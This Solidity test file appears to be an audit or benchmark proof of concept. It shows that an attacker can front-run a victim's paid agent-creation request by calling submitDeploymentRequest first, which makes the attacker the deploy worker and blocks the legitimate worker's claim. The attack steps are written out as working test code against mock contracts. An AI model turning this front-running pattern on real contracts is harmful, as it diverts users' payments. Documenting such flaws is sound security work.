// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_108_L04_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xCAFE);
    uint256 constant COST = 100e18;
    string constant BASE64 = "base64Proposal";
    string constant URL = "https://example.com";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        _setupPayment();
        _fundVictim();

        bytes32 projectA = keccak256("projectA");
        bytes32 reqA = _createPaidRequest(projectA);

        bytes4 sel = bytes4(keccak256("submitDeploymentRequest(bytes32,bytes32)"));
        bytes memory dataA = abi.encodeWithSelector(sel, projectA, reqA);
        vm.startPrank(workerAddress);
        bool okBefore = _probe("claim", address(blueprint), dataA);
        vm.stopPrank();
        assertTrue(okBefore, "legit claim before attack failed");

        bytes32 projectB = keccak256("projectB");
        bytes32 reqB = _createPaidRequest(projectB);

        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(projectB, reqB);

        bytes memory dataB = abi.encodeWithSelector(sel, projectB, reqB);
        vm.startPrank(workerAddress);
        bool okAfter = _probe("claim", address(blueprint), dataB);
        vm.stopPrank();
        assertFalse(okAfter, "legit claim after attack should fail");

        (, address deployWorker) = blueprint.requestDeploymentStatus(reqB);
        assertEq(deployWorker, ATTACKER, "attacker should be worker");
        assertEq(mockToken.balanceOf(VICTIM), 0, "victim should have paid");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
    }

    function _fundVictim() private {
        mockToken.mint(VICTIM, COST * 2);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createPaidRequest(bytes32 projectId) private returns (bytes32) {
        vm.prank(VICTIM);
        return blueprint.createAgentWithToken(
            projectId, BASE64, dummyAddress, URL, address(mockToken)
        );
    }
}
